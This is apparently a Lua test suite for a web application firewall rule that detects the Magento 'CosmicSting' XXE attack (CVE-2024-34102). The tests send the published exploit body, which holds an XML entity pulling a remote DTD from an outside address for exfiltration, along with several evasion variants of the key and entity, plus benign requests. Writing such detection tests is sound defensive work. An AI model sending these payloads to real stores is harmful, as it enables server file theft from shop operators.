-- Tests for the Magento "CosmicSting" XXE detector (rule 10038, WAF_CVE;
-- CVE-2024-34102, APSB24-40). Production tier: logonly (burn-in).
--
-- Exploit (Assetnote / slcyber write-up; spacewasp CVE-2024-34102.md):
--   POST /rest/all/V1/guest-carts/<any>/estimate-shipping-methods  (JSON)
--   {"address":{"totalsReader":{"collectorList":{"totalCollector":
--     {"sourceData":{"data":"<?xml …<!ENTITY % sp SYSTEM \"http://…/dtd.xml\">…",
--      "options":16}}}}}}
--   The nested deserializer fills constructor parameters down to a
--   SimpleXMLElement's sourceData; the XML reads a remote DTD (XXE).
--
-- SOURCE_DATA: a `sourceData` key (as Magento reads names: `_` dropped, case
-- ignored) anywhere in a web API call's input. XML_ENTITY: an XML entity
-- declaration in a REST JSON body's values (\u-unescaped).

_G.ngx = {
  now           = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, _) end,
  ERR           = 0, WARN = 1, INFO = 2,
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local snap = waf.get_config()
check(snap.rule_cve_magento_cosmicsting == "logonly",
  "rule 10038 ships at logonly (got " .. tostring(snap.rule_cve_magento_cosmicsting) .. ")")
for k, _ in pairs(snap) do
  if k:sub(1, 5) == "rule_" then waf.set_rule(k, "disabled") end
end
waf.set_rule("rule_cve_magento_cosmicsting", "block")

local EST = "/rest/all/V1/guest-carts/test-assetnote/estimate-shipping-methods"
local XXE = '<?xml version=\\"1.0\\" ?> <!DOCTYPE r [ <!ELEMENT r ANY > ' ..
  '<!ENTITY % sp SYSTEM \\"http://203.0.113.9:9999/dtd.xml\\"> %sp; %param1; ]> <r>&exfil;</r>'

local function poc(key, data)
  return '{"address":{"totalsReader":{"collectorList":{"totalCollector":{"' .. (key or "sourceData") ..
    '":{"data":"' .. (data or XXE) .. '","options":16}}}}}}'
end

local function req(uri, body, opts)
  opts = opts or {}
  local headers = { ["content-type"] = opts.ct or "application/json" }
  headers["content-length"] = tostring(#body)
  return {
    uri = uri, raw_uri = opts.raw or uri, args = opts.args or "", method = opts.method or "POST",
    ip = "203.0.113.7", headers = headers, body = body, cookie = "",
    body_unread = opts.unread, body_deferred = opts.deferred,
  }
end

local function fires(ctx, tag, label)
  local hit, reason, _, action, _, rule_id = waf.check(ctx)
  check(hit == true, label .. " — hit (got " .. tostring(hit) .. ")")
  check(reason == "WAF_CVE:CVE_2024_34102:MAGENTO_COSMICSTING:" .. tag,
    label .. " — reason …:" .. tag .. " (got " .. tostring(reason) .. ")")
  check(action == "block", label .. " — block (got " .. tostring(action) .. ")")
  if rule_id ~= nil then
    check(tonumber(rule_id) == 10038, label .. " — rule 10038 (got " .. tostring(rule_id) .. ")")
  end
end
local function clean(ctx, label)
  local hit, reason = waf.check(ctx)
  check(hit ~= true, label .. " — must not fire (got " .. tostring(reason) .. ")")
end

-- ── The PoC and its routes ─────────────────────────────────────────────────
fires(req(EST, poc()), "SOURCE_DATA", "the published PoC")
fires(req("/rest/default/V1/carts/mine/estimate-shipping-methods", poc()), "SOURCE_DATA", "customer cart")
fires(req("/rest/V1/guest-carts/x/collect-totals", poc(), { method = "PUT" }), "SOURCE_DATA", "PUT collect-totals")
fires(req("/index.php/rest/all/V1/guest-carts/x/estimate-shipping-methods", poc()), "SOURCE_DATA", "/index.php/rest/")
fires(req("/rest/default/async/V1/guest-carts/x/estimate-shipping-methods", poc()), "SOURCE_DATA", "async route")
fires(req("/shop/REST/all/v1/guest-carts/x/estimate-shipping-methods", poc()), "SOURCE_DATA", "subdirectory, case")

-- ── Spellings Magento reads as the same name ───────────────────────────────
fires(req(EST, poc("source_data")), "SOURCE_DATA", "snake_case")
fires(req(EST, poc("SOURCEDATA")), "SOURCE_DATA", "upper case")
fires(req(EST, poc("\\u0073ourceData")), "SOURCE_DATA", "\\u-escaped key")
fires(req(EST, poc(), { ct = "application/json; charset=utf-8" }), "SOURCE_DATA", "JSON with a charset")

-- ── The XXE without the key (another chain) ────────────────────────────────
fires(req(EST, poc("anotherParam")), "XML_ENTITY", "entity in a value, other key")
fires(req(EST, poc("x", (XXE:gsub("<!ENTITY", "\\u003c!ENTITY")))), "XML_ENTITY", "\\u003c-escaped entity")
fires(req(EST, poc("x", (XXE:gsub("<!ENTITY", "<!entity")))), "XML_ENTITY", "lower-case entity")

-- ── Other carriers of the key ──────────────────────────────────────────────
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods", "{}", { method = "PUT",
  args = "address[totalsReader][collectorList][totalCollector][sourceData][data]=x" }),
  "SOURCE_DATA", "the key in the query")
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods",
  "address%5BtotalsReader%5D%5Bsource_data%5D%5Bdata%5D=x", { ct = "application/x-www-form-urlencoded" }),
  "SOURCE_DATA", "the key in a form body")
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods",
  '<?xml version="1.0"?><address><totalsReader><sourceData><data>x</data></sourceData></totalsReader></address>',
  { ct = "application/xml" }), "SOURCE_DATA", "REST XML element")
fires(req("/soap/default", '<?xml version="1.0"?><env:Envelope><env:Body><m:x><ns1:sourceData>x</ns1:sourceData>' ..
  '</m:x></env:Body></env:Envelope>', { ct = "text/xml", args = "services=quoteGuestShippingMethodManagementV1" }),
  "SOURCE_DATA", "SOAP element")

-- ── Must not fire ──────────────────────────────────────────────────────────
clean(req(EST, '{"address":{"region":"Attica","country_id":"GR","postcode":"10431","city":"Athens",' ..
  '"street":["Panepistimiou 1"],"telephone":"2100000000","firstname":"A","lastname":"B"}}'),
  "a real estimate-shipping-methods call")
clean(req(EST, '{"address":{"street":["sourceData"],"city":"x"}}'), "the word in a value, not a key")
clean(req("/rest/default/V1/cmsPage/5", '{"page":{"content":"<!DOCTYPE html><html><body>hi</body></html>"}}',
  { method = "PUT" }), "a CMS page with an HTML doctype")
clean(req("/catalog/product/view", poc()), "not a web API path")
clean(req(EST, poc(), { method = "GET" }), "REST GET (no body read for the API)")
clean(req(EST, poc(), { unread = true }), "panel gate, body unread")
clean(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods",
  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "b">]><address>&a;</address>', { ct = "application/xml" }),
  "XML_ENTITY is JSON-only (REST XML entities are not this rule's)")

-- ── Modes ──────────────────────────────────────────────────────────────────
waf.set_rule("rule_cve_magento_cosmicsting", "logonly")
do
  local hit, reason, _, action = waf.check(req(EST, poc()))
  check(reason == "WAF_CVE:CVE_2024_34102:MAGENTO_COSMICSTING:SOURCE_DATA", "logonly records the reason (got " .. tostring(reason) .. ")")
  check(action == "logonly", "logonly action (got " .. tostring(action) .. ", hit " .. tostring(hit) .. ")")
end
waf.set_rule("rule_cve_magento_cosmicsting", "disabled")
clean(req(EST, poc()), "disabled")

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("OK: cfm_waf magento cosmicsting tests passed")
